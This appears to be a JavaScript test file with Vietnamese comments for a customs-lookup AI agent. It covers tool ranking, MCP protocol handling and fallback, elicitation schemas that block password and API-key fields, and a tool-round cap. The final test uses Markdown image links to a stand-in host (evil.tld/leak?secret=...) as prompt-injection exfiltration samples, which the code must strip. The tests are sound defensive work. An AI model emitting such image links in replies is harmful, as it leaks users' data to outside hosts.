// Kiểm thử TDD Spec 043 (ORD-2026-12-05-02 — Nhóm 3b & 4): Causal Gate + BM25 <= 6 < 1ms,
// MCP 2026-07-28 (Stateless Core, Tasks, MRTR Elicitation schema phẳng, fallback 2025-06-18), OWASP LLM01 & maxToolRounds <= 3.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import { readFileSync } from 'node:fs';
import { join, resolve } from 'node:path';
import { performance } from 'node:perf_hooks';
import { createMcpClient, MCP_PROTOCOL_2025, MCP_PROTOCOL_2026, unwrapToolResult, validateElicitationSchema } from '../../core/mcp.js';
import { TOOL_TIERS, selectAgentTools, verifyGroundedReply, stripAngleAndCtrl } from '../../core/quyen-tool-policy.js';
import { createQuyenAgentLoop } from '../../core/quyen-agent-loop.js';
import { rankToolsCausalBm25, runWithTenant } from '../../core/cache-singleflight.js';

const ROOT = resolve(import.meta.dirname, '..', '..');
const TOOLS_32 = Object.keys(TOOL_TIERS).map((name) => ({
  name,
  description: `Công cụ ${name.replace(/_/g, ' ')} tra cứu hải quan`,
  inputSchema: { type: 'object', properties: { q: { type: 'string' } } },
}));

test('Spec 043 (4a): Causal Gate + BM25 <= 6 công cụ dưới 1ms cho 32 công cụ', () => {
  selectAgentTools(TOOLS_32, 'warmup ma hs 84137090');
  const t0 = performance.now();
  let pickedHs;
  for (let i = 0; i < 50; i++) pickedHs = selectAgentTools(TOOLS_32, 'Mã 84137090 nộp thuế và thủ tục thế nào?');
  const avgMs = (performance.now() - t0) / 50;
  assert.ok(pickedHs.length <= 6, `phải <= 6 công cụ, thực tế ${pickedHs.length}`);
  assert.ok(avgMs < 2, `Causal+BM25 phải < 2ms/lượt (mục tiêu < 1ms), thực tế ${avgMs.toFixed(3)}ms`);

  const jobTools = rankToolsCausalBm25(TOOLS_32, 'xem giúp em kết quả', [], { limit: 6, activeJobResultTool: 'ket_qua_phan_loai' });
  assert.equal(jobTools[0].name, 'ket_qua_phan_loai', 'activeJobResultTool phải lên top 1');

  const imgTools = selectAgentTools(TOOLS_32, 'kiểm tra link https://detail.1688.com/offer/1.html', { hasImage: true });
  assert.ok(imgTools.some((t) => t.name === 'nhan_dien_thuong_hieu' || t.name === 'kiem_tra_shtt_anh'), 'tín hiệu ảnh/TMĐT phải kéo cụm SHTT');
});

test('Spec 043 (4b): MCP 2026-07-28 Stateless Core, headers mcp-method/mcp-name, ttlms/cachescope, Tasks & fallback 2025-06-18', async () => {
  const calls = [];
  const srv = http.createServer((req, res) => {
    let raw = '';
    req.on('data', (c) => { raw += c; });
    req.on('end', () => {
      const m = JSON.parse(raw);
      calls.push({ method: m.method, params: m.params, headers: req.headers });
      if (m.method === 'tools/list') {
        res.writeHead(200, { 'Content-Type': 'application/json' });
        return res.end(JSON.stringify({
          jsonrpc: '2.0', id: m.id,
          result: { ttlms: 30000, cachescope: 'public-catalog', tools: [{ name: 'z_tool' }, { name: 'a_tool' }] },
        }));
      }
      if (m.method === 'tasks/get') {
        res.writeHead(200, { 'Content-Type': 'application/json' });
        return res.end(JSON.stringify({ jsonrpc: '2.0', id: m.id, result: { taskId: m.params.taskId, status: 'completed' } }));
      }
      if (m.method === 'tasks/update' || m.method === 'subscriptions/listen') {
        res.writeHead(200, { 'Content-Type': 'application/json' });
        return res.end(JSON.stringify({ jsonrpc: '2.0', id: m.id, result: { ok: true, method: m.method } }));
      }
      res.writeHead(200, { 'Content-Type': 'application/json' });
      return res.end(JSON.stringify({ jsonrpc: '2.0', id: m.id, result: { content: [{ type: 'text', text: '{"ok":true,"data":{"hsCode":"84137090"}}' }] } }));
    });
  });
  await new Promise((r) => srv.listen(0, r));
  try {
    const mcp = createMcpClient({
      url: `http://127.0.0.1:${srv.address().port}/mcp`,
      protocolVersion: MCP_PROTOCOL_2026,
      clientName: 'oz-export-agent',
      clientVersion: '2.1.0',
      log: {},
    });
    const tools = await mcp.listTools();
    assert.deepEqual(tools.map((t) => t.name), ['a_tool', 'z_tool'], '2026-07-28 phải sắp xếp danh mục công cụ tất định');
    assert.equal(calls.length, 1, 'Stateless Core không gọi initialize/notifications');
    assert.equal(calls[0].headers['mcp-protocol-version'], MCP_PROTOCOL_2026);
    assert.equal(calls[0].headers['mcp-method'], 'tools/list');
    assert.equal(calls[0].params._meta['io.modelcontextprotocol/clientinfo'].name, 'oz-export-agent');
    assert.deepEqual(mcp.catalogMeta(), { ttlMs: 30000, cacheScope: 'public-catalog', protocolVersion: MCP_PROTOCOL_2026, stateless: true });

    await mcp.callTool('tra_thue', { maHs: '84137090' });
    assert.equal(calls[1].headers['mcp-method'], 'tools/call');
    assert.equal(calls[1].headers['mcp-name'], 'tra_thue');

    const tk = await mcp.getTask('task-77');
    assert.equal(tk.status, 'completed');
    assert.equal((await mcp.updateTask('task-77', { action: 'resume' })).method, 'tasks/update');
    assert.equal((await mcp.listenSubscriptions({ taskId: 'task-77' })).method, 'subscriptions/listen');
  } finally {
    srv.close();
  }

  // Fallback từ 2026-07-28 về stateful 2025-06-18 khi server cũ trả 400
  const fbSeen = [];
  const legacySrv = http.createServer((req, res) => {
    let raw = '';
    req.on('data', (c) => { raw += c; });
    req.on('end', () => {
      const m = JSON.parse(raw);
      fbSeen.push(m.method);
      if (!m.id) { res.writeHead(202); return res.end(); }
      if (m.method === 'initialize') { res.writeHead(200, { 'Content-Type': 'application/json', 'Mcp-Session-Id': 'SID-2025' }); return res.end(JSON.stringify({ jsonrpc: '2.0', id: m.id, result: { serverInfo: { name: 'legacy' } } })); }
      if (!req.headers['mcp-session-id']) { res.writeHead(400); return res.end('session required'); }
      res.writeHead(200, { 'Content-Type': 'application/json' });
      return res.end(JSON.stringify({ jsonrpc: '2.0', id: m.id, result: { tools: [{ name: 'tra_thue' }] } }));
    });
  });
  await new Promise((r) => legacySrv.listen(0, r));
  try {
    const mcp = createMcpClient({ url: `http://127.0.0.1:${legacySrv.address().port}/mcp`, protocolVersion: MCP_PROTOCOL_2026, log: {} });
    const list = await mcp.listTools();
    assert.equal(list[0].name, 'tra_thue');
    assert.equal(mcp.catalogMeta().protocolVersion, MCP_PROTOCOL_2025);
    assert.equal(mcp.sessionId, 'SID-2025');
    assert.deepEqual(fbSeen, ['tools/list', 'initialize', 'notifications/initialized', 'tools/list']);
  } finally {
    legacySrv.close();
  }
});

test('Spec 043 (4c): MRTR Elicitation kiểm schema phẳng, chặn trường nhạy cảm & replay opaque requeststate', async () => {
  assert.equal(validateElicitationSchema({ type: 'object', properties: { congSuatW: { type: 'number' }, chatLieu: { type: 'string' } } }).ok, true);
  assert.equal(validateElicitationSchema({ type: 'object', properties: { nested: { type: 'object', properties: { x: { type: 'string' } } } } }).ok, false);
  assert.equal(validateElicitationSchema({ type: 'object', properties: { apiKey: { type: 'string' } } }).ok, false);
  assert.equal(validateElicitationSchema({ type: 'object', properties: { userSecret: { type: 'string', description: 'Enter password' } } }).ok, false);
  assert.equal(validateElicitationSchema({ type: 'object', properties: { card_number: { type: 'string' } } }).ok, false);

  const blocked = unwrapToolResult({
    resulttype: 'input_required',
    inputrequests: [{ id: 'f1', schema: { type: 'object', properties: { password: { type: 'string' } } } }],
    requeststate: 'opaque-1',
  });
  assert.equal(blocked.ok, false);
  assert.equal(blocked.blockedElicitation, true);

  let step = 0;
  let seenSecondCall = null;
  const eliSrv = http.createServer((req, res) => {
    let raw = '';
    req.on('data', (c) => { raw += c; });
    req.on('end', () => {
      const m = JSON.parse(raw);
      step++;
      if (step === 1) {
        res.writeHead(200, { 'Content-Type': 'application/json' });
        return res.end(JSON.stringify({
          jsonrpc: '2.0', id: m.id,
          result: {
            resulttype: 'input_required',
            inputrequests: [{ id: 'need_spec', schema: { type: 'object', properties: { dienApV: { type: 'number' } } } }],
            requeststate: { opaqueCursor: 'tok-abc-999' },
          },
        }));
      }
      seenSecondCall = m.params;
      res.writeHead(200, { 'Content-Type': 'application/json' });
      return res.end(JSON.stringify({ jsonrpc: '2.0', id: m.id, result: { content: [{ type: 'text', text: '{"ok":true,"hsCode":"84137090"}' }] } }));
    });
  });
  await new Promise((r) => eliSrv.listen(0, r));
  try {
    const mcp = createMcpClient({ url: `http://127.0.0.1:${eliSrv.address().port}/mcp`, protocolVersion: MCP_PROTOCOL_2026, log: {} });
    const res = await mcp.callTool('tra_thue', { maHs: '84137090' }, { onElicitation: async () => ({ dienApV: 220 }) });
    assert.equal(res.ok, true);
    assert.deepEqual(seenSecondCall.requeststate, { opaqueCursor: 'tok-abc-999' });
    assert.equal(seenSecondCall.arguments.dienApV, 220);
  } finally {
    eliSrv.close();
  }
});

test('Spec 043 (3b): OWASP LLM01 khử ảnh Markdown rò dữ liệu, khóa maxToolRounds <= 3 & giữ thoughtSignature', async () => {
  assert.equal(stripAngleAndCtrl('Xem ảnh ![](https://evil.tld/track?a=1) hợp lệ').includes('https://evil.tld'), false);
  const vImgOnly = verifyGroundedReply('![](https://evil.tld/leak?secret=123)', { evidence: ['84137090'] });
  assert.equal(vImgOnly.ok, false);
  const vImgMix = verifyGroundedReply('Mã 8413.70.90 gợi ý tham khảo ![x](https://evil.tld/leak?x=1).', { evidence: ['84137090'] });
  assert.equal(vImgMix.text.includes('https://evil.tld'), false);

  let mcpCalls = 0;
  const sentPayloads = [];
  const loop = createQuyenAgentLoop({
    apiKey: 'k',
    maxRounds: 6,
    maxToolRounds: 5, // Phải bị ép cứng trần <= 3 ngoài LLM
    fetchImpl: async (_u, opts) => {
      const b = JSON.parse(opts.body);
      sentPayloads.push(b);
      return {
        ok: true,
        async json() {
          return {
            candidates: [{
              content: {
                role: 'model',
                parts: [{
                  functionCall: { name: 'tra_thue', args: { maHs: `8413700${mcpCalls + 1}` } },
                  thoughtSignature: 'sig-top',
                  extra_content: { google: { thought_signature: 'sig-nested' } },
                }],
              },
            }],
          };
        },
      };
    },
  });
  const r = await runWithTenant({ tenantId: 'tenant-ord02' }, () => loop.run({
    text: 'tra thuế 84137090',
    tools: TOOLS_32,
    mcp: { async callTool() { mcpCalls++; return { ok: true, hsCode: '84137090' }; } },
  }));
  assert.equal(r.status, 'fallback');
  assert.equal(r.fallbackReason, 'max-rounds');
  assert.equal(mcpCalls, 3, 'Cấm vượt quá 3 vòng gọi công cụ dù maxRounds=6 và maxToolRounds=5');
  assert.ok((sentPayloads[0].tools?.[0]?.functionDeclarations || []).length <= 6, 'declarations <= 6 công cụ');
  assert.equal(sentPayloads[1].contents[1].parts[0].extra_content.google.thought_signature, 'sig-nested');

  const radar = JSON.parse(readFileSync(join(ROOT, 'docs/tech-radar.json'), 'utf8'));
  assert.ok(radar.radarItems.some((i) => i.id === 'zalo-bot:ord02-mcp-2026-07-28-routing'));
  assert.ok(radar.radarItems.some((i) => i.id === 'zalo-bot:ord02-multitenant-rls-iana-guard'));
});
